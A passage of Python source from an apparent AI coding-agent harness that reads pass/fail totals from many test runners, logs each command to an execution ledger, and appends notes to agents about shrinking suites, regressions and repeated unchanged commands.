#: again**, and only 13 ended green. The regression note fired in 3 runs. The
#: check was right and blind.
#:
#: Each reader yields (passed, failed) and the total is their sum, because a
#: runner that reports a total separately does not always agree with it -
#: Playwright counts flaky and skipped tests in neither column.
#:
#: Each is read within its own summary line (launch review): read across lines, "Tests: 3 failed, 3 total" followed by
#: "Snapshots: 2 passed" counted two passing tests, and pytest's bare "(\d+) passed" matched any line.
_JEST = re.compile(r"Tests:[^\n]*")  # "Tests:       1 failed, 5 passed, 6 total"
_VITEST = re.compile(r"Tests\s+[^\n]*?\d+\s+(?:passed|failed)[^\n]*")  # "Tests  5 passed | 1 failed (6)"
# cargo-nextest, the Rust packs' runner: "Summary [   0.012s] 4 tests run: 3 passed, 1 failed, 0 skipped" (deep review
# 2026-11-18: no pattern read it, so every Rust run's ledger had no counts).
_NEXTEST = re.compile(r"Summary \[[^\]]*\][^\n]*?\btests? run:[^\n]*")
_PASSED = re.compile(r"(\d+)\s+passed")
_FAILED = re.compile(r"(\d+)\s+failed")
# Playwright: "  3 failed" on its own line, the failed tests listed under it, then "  2 passed (30.0s)" - or "(4.7m)"
# on a run over a minute, which the seconds-only form never read.
_PLAYWRIGHT_PASSED = re.compile(r"^\s*(\d+)\s+passed\s+\([\d.]+(?:m?s|m|h)\)", re.M)
_PLAYWRIGHT_FAILED = re.compile(r"^\s*(\d+)\s+failed\s*$", re.M)
# pytest's closing line: "===== 23 passed, 9 warnings, 9 errors in 4.34s =====", "7 failed, 80 passed, 19 errors in
# 5.79s" with -q. Anchored at the line's start, so cargo's "test result: ... 1 failed; ... finished in 0.00s" is not it.
_PYTEST = re.compile(r"^[= ]*(\d+ [a-z]+(?:, \d+ [a-z]+)*) in [\d.]+s\b", re.M)
_PYTEST_COLLECTION_STOPPED = re.compile(r"Interrupted: \d+ errors? during collection")
# cargo's own runner, one line per test binary: "test result: FAILED. 3 passed; 1 failed;".
_CARGO = re.compile(r"test result: \w+\. (\d+) passed; (\d+) failed")
# go: one "--- PASS:" / "--- FAIL:" line per test.
_GO_PASS = re.compile(r"^---\s+PASS:", re.M)
_GO_FAIL = re.compile(r"^---\s+FAIL:", re.M)


def _on_its_last_line(pattern: re.Pattern[str]) -> Callable[[str], tuple[int, int] | None]:
    """A reader of the last summary line `pattern` finds: a runner run twice in one output (a watch rerun) said its
    latest totals last."""
    def read(text: str) -> tuple[int, int] | None:
        lines = pattern.findall(text)
        if not lines:
            return None
        passed, failed = _PASSED.search(lines[-1]), _FAILED.search(lines[-1])
        return int(passed.group(1)) if passed else 0, int(failed.group(1)) if failed else 0
    return read


def _playwright(text: str) -> tuple[int, int] | None:
    """Playwright's last "N failed" and "N passed (time)": two lines, with the list of failed tests between them."""
    passed, failed = _PLAYWRIGHT_PASSED.findall(text), _PLAYWRIGHT_FAILED.findall(text)
    if not (passed or failed):
        return None
    return int(passed[-1]) if passed else 0, int(failed[-1]) if failed else 0


def _pytest(text: str) -> tuple[int, int] | None:
    """pytest's last closing line; a test that errored (at setup, say) is a failure. Measured: "23 passed, 9 warnings,
    9 errors" was read as 23 of 23 passed, so a change that turned tests into setup errors read as a smaller suite.
    Errors that stopped collection ran no test, and are not counted as tests."""
    lines = _PYTEST.findall(text)
    if not lines:
        return None
    counts: dict[str, int] = {}
    for number, word in re.findall(r"(\d+) ([a-z]+)", lines[-1]):
        counts[word.rstrip("s") if word.startswith("error") else word] = int(number)
    errors = 0 if _PYTEST_COLLECTION_STOPPED.search(text) else counts.get("error", 0)
    return counts.get("passed", 0), counts.get("failed", 0) + errors


def _cargo(text: str) -> tuple[int, int] | None:
    """cargo's own runner: the sum of its lines, one per test binary (the library, each file under `tests/`, the
    doc-tests); reading only the first counted the library's tests alone."""
    found = _CARGO.findall(text)
    return (sum(int(p) for p, _ in found), sum(int(f) for _, f in found)) if found else None


def _go(text: str) -> tuple[int, int] | None:
    passed, failed = len(_GO_PASS.findall(text)), len(_GO_FAIL.findall(text))
    return (passed, failed) if passed or failed else None


def _maven(text: str) -> tuple[int, int] | None:
    """Surefire's totals: the run's own line under "Results:", or, when quiet printed only the lines per class
    (each ending "-- in <class>"), their sum. Errors are failures too; skipped tests are neither."""
    found = [(m.group(0), [int(n) for n in m.groups()]) for m in _MAVEN.finditer(text)]
    if not found:
        return None
    whole = [counts for line, counts in found if " -- in " not in line]
    rows = whole[-1:] or [counts for _, counts in found]
    run, failures, errors, skipped = (sum(column) for column in zip(*rows))
    return max(run - failures - errors - skipped, 0), failures + errors


def _dotnet(text: str) -> tuple[int, int] | None:
    """`dotnet test`'s line per test project - "Failed!  - Failed:  1, Passed:  3, ..." - summed."""
    found = _DOTNET.findall(text)
    return (sum(int(p) for _, p in found), sum(int(f) for f, _ in found)) if found else None


def _rspec(text: str) -> tuple[int, int] | None:
    """RSpec's "23 examples, 14 failures, 2 pending"; an error outside the examples is a failure."""
    found = _RSPEC.search(text)
    if not found:
        return None
    examples, failures, pending, outside = (int(n or 0) for n in found.groups())
    return max(examples - failures - pending, 0), failures + outside


def _phpunit(text: str) -> tuple[int, int] | None:
    """PHPUnit's "OK (48 tests, 90 assertions)", or "Tests: 10, Assertions: 20, Errors: 1, Failures: 2, ..."."""
    ok = _PHPUNIT_OK.search(text)
    if ok:
        return int(ok.group(1)), 0
    found = _PHPUNIT.search(text)
    if not found:
        return None
    counts = {name: int(n) for name, n in re.findall(r"(\w+):\s*(\d+)", found.group(0))}
    failed = counts.get("Errors", 0) + counts.get("Failures", 0)
    left_out = counts.get("Skipped", 0) + counts.get("Incomplete", 0)
    return max(counts.get("Tests", 0) - failed - left_out, 0), failed


def _gotestsum(text: str) -> tuple[int, int] | None:
    """gotestsum's "DONE 40 tests, 2 skipped, 4 failures, 1 error in 0.5s"; a package that did not build is a failure."""
    found = _GOTESTSUM.search(text)
    if not found:
        return None
    counts = {word.rstrip("s"): int(n) for n, word in re.findall(r"(\d+) (tests?|skipped|failures?|errors?)", found.group(0))}
    failed = counts.get("failure", 0) + counts.get("error", 0)
    return max(counts.get("test", 0) - counts.get("failure", 0) - counts.get("skipped", 0), 0), failed


def _minitest(text: str) -> tuple[int, int] | None:
    """Minitest's (and `rails test`'s) "5 runs, 9 assertions, 1 failures, 1 errors, 0 skips"."""
    found = _MINITEST.search(text)
    if not found:
        return None
    runs, failures, errors, skips = (int(n) for n in found.groups())
    return max(runs - failures - errors - skips, 0), failures + errors


def _gradle(text: str) -> tuple[int, int] | None:
    """Gradle's "5 tests completed, 1 failed, 1 skipped", which it prints when a test failed."""
    found = _GRADLE.search(text)
    if not found:
        return None
    completed, failed, skipped = (int(n or 0) for n in found.groups())
    return max(completed - failed - skipped, 0), failed


_MINITEST = re.compile(r"\b(\d+) runs?, \d+ assertions?, (\d+) failures?, (\d+) errors?, (\d+) skips?")
_GRADLE = re.compile(r"\b(\d+) tests? completed, (\d+) failed(?:, (\d+) skipped)?")
_GOTESTSUM = re.compile(r"^DONE \d+ tests?(?:, \d+ (?:skipped|failures?|errors?))* in [\d.]+m?s", re.M)
_MAVEN = re.compile(r"Tests run: (\d+), Failures: (\d+), Errors: (\d+), Skipped: (\d+)[^\n]*")
_DOTNET = re.compile(r"(?:Passed|Failed)!\s+-\s+Failed:\s+(\d+),\s+Passed:\s+(\d+)")
_RSPEC = re.compile(r"\b(\d+) examples?, (\d+) failures?(?:, (\d+) pending)?(?:, (\d+) errors? occurred outside of examples)?")
_PHPUNIT_OK = re.compile(r"^OK \((\d+) tests?, \d+ assertions?\)", re.M)
_PHPUNIT = re.compile(r"^Tests: \d+, Assertions: \d+(?:, \w+: \d+)*\.", re.M)

#: Every runner's reader, by the name the language table's `test_totals` uses. Maven and .NET added after the
#: rule-coverage counter (LR.46) measured their runs recorded with no counts; Minitest (the Rails pack's runner) and
#: Gradle by the deep review (2026-11-18).
_READERS: tuple[tuple[str, Callable[[str], tuple[int, int] | None]], ...] = (
    ("jest", _on_its_last_line(_JEST)), ("vitest", _on_its_last_line(_VITEST)), ("pytest", _pytest),
    ("playwright", _playwright), ("cargo", _cargo), ("go", _go), ("nextest", _on_its_last_line(_NEXTEST)),
    ("maven", _maven), ("dotnet", _dotnet), ("rspec", _rspec), ("phpunit", _phpunit),
    ("gotestsum", _gotestsum), ("minitest", _minitest), ("gradle", _gradle),
)

#: A runner whose output prints another's summary lines inside its own, and whose own summary is the one that counts.
#: nextest prints each failing test's captured output, and that holds libtest's own "test result: FAILED. 0 passed;
#: 1 failed" - measured: a nextest run of 44 tests, 15 failing, was recorded as 0 of 1. gotestsum prints go's
#: "--- FAIL:" lines with its own "DONE" summary.
_PRINTS_THE_LINES_OF = {"nextest": "cargo", "gotestsum": "go"}

#: Every runner whose printed totals are counted, by the name the language table's `test_totals` uses ("tap" for
#: `node --test` and anything TAP-compatible).
RUNNERS_COUNTED = ("tap", *(name for name, _ in _READERS))


def _the_counts_a_test_run_reported(result: dict) -> dict:
    """`{"passed": n, "failed": n, "tests": n}` summed over every runner the output reports, or `{}`.

    Recorded so a later run of the same command can be compared against it.
    Without this the ledger knows a command ran and what it exited with, and
    nothing about whether it did more or less than last time.

    Every runner, not the first: one command can run several. `node --test x && playwright test` stopped at the TAP
    totals (a sprint summary said "Test Cases: 36" for 36 unit tests and 10 browser tests), and a fullstack pack's
    `npm test`, Vitest then pytest, at Vitest's: measured, 20 page tests added beside 33 passing pytest tests read as
    20 tests, and the stage was warned that the suite had shrunk and not to remove tests.
    """
    text = f"{result.get('stdout') or ''}\n{result.get('stderr') or ''}"
    found: list[tuple[int, int, int]] = []
    passed, failed, tests = (_TAP_PASS.search(text), _TAP_FAIL.search(text), _TAP_TESTS.search(text))
    if passed and failed and tests:
        # TAP's own total, which counts a skipped test too. Its "# pass 36" is no other runner's line.
        found.append((int(passed.group(1)), int(failed.group(1)), int(tests.group(1))))
    read = {name: counted for name, reader in _READERS if (counted := reader(text)) and any(counted)}
    for name, inside in _PRINTS_THE_LINES_OF.items():
        if name in read:
            read.pop(inside, None)
    found += [(ok, bad, ok + bad) for ok, bad in read.values()]
    if not found:
        return {}
    return {key: sum(counts[i] for counts in found) for i, key in enumerate(("passed", "failed", "tests"))}


#: The totals of the last command's whole output, read before it was cut for the model, with the output as it was
#: shown: `(stdout shown, stderr shown, totals)`. Measured: Playwright prints "N failed", the failed tests, then
#: "N passed"; on a long run the cut kept the head and the tail and dropped the "N failed" line, so 93 failing tests of
#: 97 were recorded as 4 of 4 passing, and when one fewer passed the stage was told its suite had shrunk.
_COUNTS_OF_THE_WHOLE_OUTPUT: contextvars.ContextVar[tuple[Any, Any, dict] | None] = contextvars.ContextVar(
    "counts_of_the_whole_output", default=None
)


def _as_text(printed: Any) -> str:
    """What a command printed, as text: `subprocess.TimeoutExpired` holds bytes even when the run was asked for text."""
    if isinstance(printed, bytes):
        return printed.decode("utf-8", errors="replace")
    return printed if isinstance(printed, str) else ""


def _counted_whole(stdout: Any, stderr: Any, outcome: dict) -> dict:
    """`outcome`, a command's result with its output cut for the model; the totals of the whole output kept beside it."""
    whole = {"stdout": stdout if isinstance(stdout, str) else "", "stderr": stderr if isinstance(stderr, str) else ""}
    _COUNTS_OF_THE_WHOLE_OUTPUT.set((outcome.get("stdout"), outcome.get("stderr"), _the_counts_a_test_run_reported(whole)))
    return outcome


def _the_counts_of_this_command(result: dict) -> dict:
    """The totals of the command `result` is the outcome of: of its whole output when that output is the one last cut
    here, else as `result` shows them."""
    kept = _COUNTS_OF_THE_WHOLE_OUTPUT.get()
    if kept is not None and (result.get("stdout"), result.get("stderr")) == kept[:2]:
        return dict(kept[2])
    return _the_counts_a_test_run_reported(result)


#: Said when a test command answers as it did last time and nothing has changed since.
#: Measured on a gate run: a fixer ran one test command twice in a row, then
#: another three times, each the same result, with 4,000-20,000 tokens of
#: reasoning "to reproduce the failure" between runs - the guard against a
#: call repeated with the same answer waits for four in a row.
SAME_RESULT_NOTHING_CHANGED = (
    "\n\n[The same result as this command gave here at {at} UTC - {passed} of {tests} passed - and no "
    "file has changed since. Running it again cannot show anything new: change what the failure "
    "names, or give your answer.]"
)


def _nothing_changed_since(repo_root: str, at: Any) -> bool:
    """Whether no file of the workspace changed after the moment `at` (an ISO time); False when it cannot tell."""
    try:
        moment = datetime.fromisoformat(str(at)).timestamp()
    except (TypeError, ValueError):
        return False
    return not files_changed_since(repo_root, moment)


def _fewer_pass_than_last_time(
    repo_root: str, command: Sequence[str], working_directory: str | None, result: dict
) -> str:
    """Why this run of the command passes less than the last one, or "".

    A change that takes a suite from six passing to none is the loudest thing
    that can happen in a sprint, and nothing said it. The stage sees a failure
    list and reads it as the state of the product, not as something its own
    last edit caused.

    Thirteen of the twenty-three runs with two comparable results have at
    least one: one run's `defect_fix_1_0` went 6 passing to 0 over seven
    tests, one run's `implementation` 4 to 0, one run's
    `specialist_testing_3` 10 to 8 over twelve.

    Only against the same command in the same directory, and only when the
    suite did not shrink. Comparing across different commands, or against a
    run that collected fewer tests, would report ordinary work as a
    regression - a suite legitimately passes less the moment a failing test is
    added to it, and `tests` is how this tells the two apart.
    """
    now = _the_counts_of_this_command(result)
    if not now:
        return ""
    try:
        here = _where_it_ran(working_directory)
        argv = [str(part) for part in command]
        for entry in reversed(read_execution_ledger(repo_root, by_the_agents=True)):
            if entry.get("command") != argv or entry.get("working_directory") != here:
                continue
            if "passed" not in entry or "tests" not in entry:
                continue
            if (now["passed"], now["tests"]) == (entry["passed"], entry["tests"]) and _nothing_changed_since(repo_root, entry.get("at")):
                return SAME_RESULT_NOTHING_CHANGED.format(
                    at=str(entry.get("at") or "")[11:16], passed=now["passed"], tests=now["tests"])
            if now["passed"] >= entry["passed"] and now["tests"] >= entry["tests"]:
                return ""
            
            if now["tests"] < entry["tests"]:
                gone = entry["tests"] - now["tests"]
                return (
                    f"\n\n[WARNING: Semantic Regression Detected. The test suite has shrunk. "
                    f"This ran the same command here before and found {entry['tests']} test(s), "
                    f"but now only found {now['tests']} test(s). {gone} test(s) were deleted "
                    "or skipped. DO NOT remove tests or UI features to make a suite pass. "
                    "Restore the missing functionality and its tests.]"
                )

            gone = entry["passed"] - now["passed"]
            return (
                f"\n\n[This ran the same command here before and {entry['passed']} "
                f"test(s) passed; now {now['passed']} do. {gone} test(s) that "
                "were passing have stopped. The suite is not smaller - "
                f"{entry['tests']} test(s) then, {now['tests']} now - so this "
                "is something a change since then broke, not a new test "
                "failing. Look at what changed since that run before treating "
                "the failures as the state of the product.]"
            )
    except Exception:  # noqa: BLE001 - a note must never fail a command
        return ""
    return ""


def _count_a_test_run_whose_totals_were_not_read(command: Sequence[str], result: dict) -> None:
    """Record (LR.46) a test run that printed output in no summary `_READERS` reads; changes nothing.

    Its ledger entry has no counts, so `_fewer_pass_than_last_time` and the sprint summary's totals cannot see it.
    A run that printed nothing, or never started, is not counted: there was nothing to read.
    """
    if result.get("error") or not f"{result.get('stdout') or ''}{result.get('stderr') or ''}".strip():
        return
    from app.observability import rule_coverage

    shown = " ".join(str(part) for part in list(command)[:3])[:80]
    rule_coverage.could_not_apply(
        rule_coverage.RUNNER_TOTALS,
        f"`{shown}` printed no totals in a form read (TAP, "
        f"{', '.join(name for name, _ in _READERS)})",
    )


def _a_command_of_the_pack_s_own(repo_root: str, command: Sequence[str]) -> bool:
    """Whether `command` is the project's recorded unit or acceptance command, which writes a report. Never raises."""
    try:
        from app.stacks import contract

        record = contract.read(repo_root) or {}
        argv = [str(part) for part in command]
        return any([str(part) for part in record.get(key) or []] == argv and record.get(report)
                   for key, report in (("unit_test", "unit_report"), ("acceptance_test", "acceptance_report")))
    except Exception:  # noqa: BLE001 - then it is counted, as before
        return False


def _the_counts_its_report_holds(repo_root: str, command: Sequence[str], duration_seconds: float | None) -> dict:
    """The totals of the pack's own unit or acceptance command, read from the report it wrote, when its output named
    none; `{}` otherwise. Never raises.

    Measured on three Java runs: `mvn -q` prints no summary on a green run, so every passing unit run was recorded
    with no counts, though Surefire's reports held them. A report older than the command is not this run's.
    """
    try:
        from app.acceptance import junit
        from app.stacks import contract

        record = contract.read(repo_root) or {}
        argv = [str(part) for part in command]
        for key, report in (("unit_test", "unit_report"), ("acceptance_test", "acceptance_report")):
            if [str(part) for part in record.get(key) or []] != argv or not record.get(report):
                continue
            path = Path(repo_root) / str(record.get("project") or "") / str(record[report])
            files = [path] if path.is_file() else list(path.glob("*.xml")) if path.is_dir() else []
            since = time.time() - (duration_seconds or 0) - 5
            if not files or max(f.stat().st_mtime for f in files) < since:
                return {}
            found = junit.read(path)
            if found.found and (found.passed or found.failed):
                return {"passed": found.passed, "failed": found.failed, "tests": found.passed + found.failed}
        return {}
    except Exception:  # noqa: BLE001 - the entry is written without counts, as before
        return {}


def _record_execution(
    repo_root: str,
    role_name: str,
    command: Sequence[str],
    result: dict,
    working_directory: str | None = None,
    category: str = "default",
    duration_seconds: float | None = None,
    memory_peak_bytes: int | None = None,
    earlier: dict | None = None,
) -> dict | None:
    """Append one command's outcome to the run's ledger, and return the entry (None when not written). Never raises.

    `earlier` is the kept result a repeat was answered from (`app.tools.unchanged_rerun`): the entry takes that
    run's counts, names when it was taken (`reused_from`) and how long the run it saved took (`saved_seconds`).

    Verification is otherwise self-reported: a specialist writes
    `tests: ["ran pytest, all green"]` and nothing establishes whether anything
    ran. The executor knows the truth - it has the argv and the exit code - and
    used to discard it the moment the tool result was consumed.

    Refusals are recorded too. A specialist that tried to run a test and was
    refused is materially different from one that never tried, and only this
    can tell them apart.

    `working_directory` is part of the record because it is part of the
    command. Without it, one run's `node --test` under
    `/simple-to-do-list-app` and under `simple-to-do-list-app` were one entry,
    so "you already ran this" was answered from the wrong history. Keying on
    argv alone is the mistake finding 68 already made once.
    """
    path = _ledger_path(repo_root)
    if path is None:
        return None
    try:
        totals = dict(earlier.get("counts") or {}) if earlier else _the_counts_of_this_command(result)
        if category == "test" and not totals and not earlier:
            totals = _the_counts_its_report_holds(repo_root, command, duration_seconds)
        # A pack's own command writes its report whenever a test runs, and that report was read above: one with no
        # fresh report ran no test (it did not compile, or the product did not start), which is not a summary
        # left unread. Measured on the C# and Java runs: those were most of the counter's notes.
        if category == "test" and not totals and not earlier and not _a_command_of_the_pack_s_own(repo_root, command):
            _count_a_test_run_whose_totals_were_not_read(command, result)
        entry = {
            "at": datetime.now(timezone.utc).isoformat(),
            "role": role_name,
            "stage": _the_stage_running_now(),
            "command": [str(part) for part in command],
            "working_directory": _where_it_ran(working_directory),
            "category": category,
            "returncode": _as_exit_code(result.get("returncode")),
            "error": result.get("error"),
            "by": "harness" if running_for_the_harness() else "agent",
            # How long it actually took. Nothing reads this yet; it is here so
            # B3's measured timeout - p95 of a category's successful runs on
            # this stack, doubled - has evidence to derive from. A constant
            # measured on one toolchain and typed into source is what class C
            # exists to retire, and `TOOLCHAIN_TIMEOUT_SCALE` is currently one.
            "duration_seconds": (
                round(duration_seconds, 3) if duration_seconds is not None else None
            ),
            **totals,
        }
        if memory_peak_bytes:
            # The most the command's process tree held while it ran
            # (`_MEMORY_PEAK_OF_THE_COMMAND`), so a worker killed for memory
            # has a record naming the command that grew.
            entry["memory_peak_mb"] = round(memory_peak_bytes / 1024**2, 1)
        again = _MEASURING_AGAIN.get()
        if again:
            entry["measured_again"] = True
        if again or entry["returncode"] is not None or held_to_its_time_limit(result):
            # The product it ran on, so a later reader knows whether it speaks of the product as it is now (LF.2613).
            from app.acceptance.unstable import code_fingerprint

            product = code_fingerprint(repo_root)
            if product:
                entry["product"] = product
        if earlier:
            # A repeat answered from an earlier result, not run: what the audit counts as time saved.
            entry["reused_from"] = earlier.get("at")
            entry["saved_seconds"] = earlier.get("seconds")
        with path.open("a", encoding="utf-8") as handle:
            handle.write(json.dumps(entry) + "\n")
        return entry
    except OSError:
        logger.debug("Could not append to the execution ledger", exc_info=True)
        return None


#: Set while the harness runs a command itself - its scaffold, its runs of
#: the suites, its CI measurements - rather than on an agent's behalf.
#:
#: Every guard that steers an agent away from repeating itself was applied to
#: the harness too. On one run the agents had run the acceptance suite three
#: times with nothing written between, so when the harness measured the state
#: the sprint was accepted in, the sandbox withheld the run ("Not running this
#: again ... you already have the answer"): the accepted baseline recorded no
#: acceptance results at all, so the next sprint's CI could not see a criterion
#: regress, and the same refusal at the release gate would have held a finished
#: product back as "the suite did not run". The harness measures; it is not
#: told it already knows.
_FOR_THE_HARNESS: contextvars.ContextVar[bool] = contextvars.ContextVar("for_the_harness", default=False)


def running_for_the_harness() -> bool:
    """Whether the command being run now is the harness's own."""
    return _FOR_THE_HARNESS.get()


def read_execution_ledger(repo_root: str, limit: int = 200, *, by_the_agents: bool = False) -> list[dict]:
    """Every command this run actually ran, oldest first. Never raises.

    `by_the_agents` leaves out the harness's own runs, for the questions that
    are about what an agent did: whether it is repeating itself, and whether
    it ran the command it says proves its fix.
    """
    path = _ledger_path(repo_root)
    if path is None or not path.is_file():
        return []
    entries: list[dict] = []
    try:
        for line in path.read_text(encoding="utf-8").splitlines()[-limit:]:
            try:
                entry = json.loads(line)
            except ValueError:
                continue
            if by_the_agents and isinstance(entry, dict) and entry.get("by") == "harness":
                continue
            entries.append(entry)
    except OSError:
        return []
    return entries


_ANSWERS_WITH_EXIT_ONE = frozenset({"grep", "diff", "cmp"})
"""Commands whose exit 1 is an answer, not a breakage.

`grep` exits 1 when it matches nothing. That is a complete and correct reply
to the question asked - "this text is not in that file" - and the only one of
these currently on any allowlist. `diff` and `cmp` are here because their exit
1 means the same kind of thing, so adding either later cannot reintroduce this.
"""


def _ran_and_answered(command: Sequence[str], exit_code: int | None) -> bool:
    """Whether a non-zero exit is this command saying "no" rather than "broken"."""
    if exit_code != 1 or not command:
        return False
    return os.path.basename(str(command[0])) in _ANSWERS_WITH_EXIT_ONE


def failed_this_way_before(
    repo_root: str, command: Sequence[str], working_directory: str | None = None
) -> int:
    """How many times this exact command has already failed in this run.

    Measured twice on one run's `specialist_backend_2`: the agent wrote a
    `verify.js`, hit `node:fs:448 ... binding.readFileUtf8` on a path that does
    not exist, and ran the identical command four times with the identical
    failure. Earlier, one run's `specialist_ui_ux_2` made 14 identical
    `grep` calls and rode the stage into the recursion limit, failing the run.

    Nothing told either of them. A command that failed and is run again
    unchanged will fail again, and the only thing that reliably changes this
    model's behaviour is being told so in the result it just asked for - the
    "there is a file of that name at ..." hint corrected a path on the very
    next call, while the same guidance in a brief changed nothing.

    Counted from the run's own ledger, which already records argv and exit code
    for every execution, so this needs no new state.
    """
    argv = [str(part) for part in command]
    try:
        entries = read_execution_ledger(repo_root, by_the_agents=True)
    except Exception:  # noqa: BLE001 - a hint must never fail the command
        return 0
    entries = [e for e in entries if _same_invocation(e, argv, working_directory)]
    failures = [
        entry
        for entry in entries
        if entry.get("command") == argv
        and _as_exit_code(entry.get("returncode")) not in (0, None)
        # A `grep` that matched nothing exited 1 and is not a failure. Counting
        # it here told `specialist_ui_ux_1` on one run that a working
        # command had "failed" and to "change the file it runs"; it ran the
        # same grep twelve times and the run died on the repeat guard.
        and not _ran_and_answered(argv, _as_exit_code(entry.get("returncode")))
    ]
    if not failures:
        return 0
    # Only failures with NOTHING written since. An agent that edits the file
    # under test and re-runs the same command has changed the situation, and
    # telling it "running it again unchanged will fail again" is both false and
    # discouraging exactly the right behaviour.
    #
    # Caught on one run's `specialist_testing_2`, live, in the first run
    # after this check shipped: the trace is EDIT, RUN, EDIT, RUN, EDIT, RUN -
    # a specialist debugging a suite properly - and it was told twenty-six
    # times that it had changed nothing. The settled-answer middleware and the
    # repeat-read notices all treat a write as invalidating what came before;
    # this did not, and should have.
    #
    # Scoped to the command's own directory for the reason in
    # `_written_since`: a whole-workspace walk is tripped by the review
    # documents the workflow renders between stages, which the command never
    # read.
    return sum(
        1
        for entry in failures
        if not _written_since(repo_root, entry.get("at"), working_directory)
    )


#: Directories a test runner or build writes as a side effect of running.
#:
#: Deliberately NOT added to `IGNORED_DIRECTORIES`, which hides a directory
#: from every listing and read. Playwright's `test-results/` holds
#: `error-context.md`, which says why a browser test failed and which an agent
#: read to good effect on one run. Hiding it would remove the best
#: diagnostic the suite produces.
#:
#: They are excluded from one thing only: the "has anything changed since"
#: gate that decides whether to tell an agent it has re-run a command
#: unchanged. A test runner writes its report every single time it runs, so
#: the command's own output cleared the gate that suppresses the note, and the
#: note could never fire for a suite that produces a report.
#:
#: Measured across all 50 transcripts: 203 test commands were re-run inside a
#: stage with no successful write in between, and the ledger note fired once.
#: `test-results/` is present in four of the six most recent workspaces.
_RUNNER_OUTPUT_DIRECTORIES = frozenset({
    "test-results", "playwright-report", "blob-report",
    "coverage", ".nyc_output", "htmlcov",
    ".turbo", ".parcel-cache", ".vite", ".cache",
})


def _written_since(
    repo_root: str,
    when: str | None,
    working_directory: str | None = None,
) -> bool:
    """Whether anything the command could have been affected by changed since `when`.

    Scoped to the directory the command ran in, not the whole workspace. The
    gate exists to stop telling an agent "nothing has changed" when it has just
    edited the file under test, so the only writes that should clear it are
    writes where the command runs. The workflow itself writes `docs/*.md`
    between every stage, and the old whole-workspace walk counted those: on
    one run a `npm test` failing on a missing `package.json` was re-run
    three times in three different stages, each with only a rendered review
    document between them, and the "already failed N times" note never fired
    once. The agent was never told what the harness already knew.

    Falls back to the workspace root when the command named no directory, which
    is where such a command reads and writes.

    Prunes the ignored directories as it descends rather than walking
    everything and discarding afterwards. The discarding version still entered
    every tree it was about to throw away, and one `npm install` puts tens of
    thousands of files under `node_modules`. That cost was tolerable while only
    a failed command paid it; `succeeded_this_way_before` asks the same
    question after every command that works.
    """
    if not when:
        return True
    try:
        base = _resolve_a_working_directory(repo_root, working_directory)
        moment = datetime.fromisoformat(when).timestamp()
        for directory, subdirectories, files in os.walk(base):
            subdirectories[:] = [
                name
                for name in subdirectories
                if name not in IGNORED_DIRECTORIES
                and name not in _RUNNER_OUTPUT_DIRECTORIES
            ]
            for name in files:
                try:
                    if os.stat(os.path.join(directory, name)).st_mtime > moment:
                        return True
                except OSError:  # vanished mid-walk; it is not what we are after
                    continue
    except Exception:  # noqa: BLE001 - unknown means "assume it changed"
        return True
    return False


#: The most changed files a command's result names; past it, a count.
MOST_FILES_CHANGED_NAMED = 20


def files_changed_since(repo_root: str, moment: float) -> list[str]:
    """Workspace-relative files modified after `moment`, dependency and runner output pruned. Never raises.

    The same walk as `_changed_since`, which answers only whether anything
    changed. A list past `MOST_FILES_CHANGED_NAMED` ends with how many more.
    """
    found: list[str] = []
    more = 0
    try:
        for directory, subdirectories, files in os.walk(repo_root):
            subdirectories[:] = [
                name for name in subdirectories
                if name not in IGNORED_DIRECTORIES and name not in _RUNNER_OUTPUT_DIRECTORIES
                and not name.startswith(".")
            ]
            for name in files:
                if name.startswith("."):
                    continue
                path = os.path.join(directory, name)
                try:
                    if os.stat(path).st_mtime <= moment:
                        continue
                except OSError:
                    continue
                if len(found) < MOST_FILES_CHANGED_NAMED:
                    found.append(os.path.relpath(path, repo_root).replace(os.sep, "/"))
                else:
                    more += 1
    except Exception:  # noqa: BLE001 - nothing known is nothing claimed
        return []
    found.sort()
    return found + ([f"... and {more} more"] if more else [])


def _resolve_a_working_directory(repo_root: str, working_directory: str | None) -> str:
    """The absolute directory a command runs in, or the workspace root.

    Never raises: a directory that cannot be resolved is the workspace root,
    which is where a command with no `working_directory` reads and writes, so
    the fallback is the same place rather than a guess.
    """
    if not working_directory:
        return repo_root
    candidate = os.path.join(repo_root, working_directory.strip().strip("/"))
    return candidate if os.path.isdir(candidate) else repo_root


def timed_out_this_way_before(
    repo_root: str,
    command: Sequence[str],
    working_directory: str | None = None,
    category: str | None = None,
) -> int:
    """How many times this exact command has timed out with nothing written since.

    Separate from `failed_this_way_before` because a timeout records no exit
    code - the process never exited - so that function's `returncode not in
    (0, None)` test excludes every one of them.

    Worth its own check because of what a repeat costs. An ordinary repeated
    failure costs a model call; a repeated timeout costs a model call and the
    full timeout. One run's `specialist_backend_1` ran
    `node simple-to-do-list-app/index.js` twice and spent four minutes of wall
    clock on a server the sandbox has nobody to connect to - which is what the
    refusal already says, after the second 120 seconds had been paid.
    """
    argv = [str(part) for part in command]
    try:
        entries = read_execution_ledger(repo_root, by_the_agents=True)
    except Exception:  # noqa: BLE001 - a guard must never fail the command
        return 0
    # Only a timeout under at least the limit this run would get predicts
    # another. One run's `test_round_0` timed `npx playwright test` out at the
    # 120-second default; the next call, which would have had the 300-second
    # test limit, was refused as "would time out again", and the stage ran the
    # suite one test at a time with `-g` - about twenty-five invocations - where
    # the whole suite had passed in seventy seconds under the test limit before.
    allowed = TIMEOUTS.get(category or "default", TIMEOUTS["default"])
    return sum(
        1
        for entry in entries
        if _same_invocation(entry, argv, working_directory)
        and entry.get("command") == argv
        # A real timeout, not this function's own refusal, which says "already
        # timed out" and is recorded too: that run counted its refusals, and
        # "timed out 2 time(s)" became 3, 4, 5, 6 with nothing timing out.
        and str(entry.get("error") or "").lstrip().startswith("Command timed out")
        and TIMEOUTS.get(str(entry.get("category") or "default"), TIMEOUTS["default"]) >= allowed
        # Only with nothing written since, as `failed_this_way_before` counts.
        # A change can be the fix for the hang. Measured on one run: `npm test`
        # timed out twice in sprint 1's first defect fix, and from then on it
        # was refused as "would time out again" - five times, to the stages
        # fixing the hang and to the test rounds after them - so nothing could
        # check whether the fix had worked.
        and not _written_since(repo_root, entry.get("at"), working_directory)
    )


SUCCESSES_BEFORE_WITHHOLDING = 3
"""Identical passing runs allowed before the command is withheld instead.

`succeeded_this_way_before` has appended a note since the leak it documents was
measured - eleven identical `node -c` calls in eight seconds, twenty-eight
identical test runs in one stage. The note asks the agent to stop. This run
shows what happens when it does not: `defect_fix_1_0` ran

    wc -l task-manager/index.html task-manager/style.css task-manager/app.js

eleven times with a single write before the first of them. The note fired
correctly on runs four through eleven, counting up as it went - "already passed
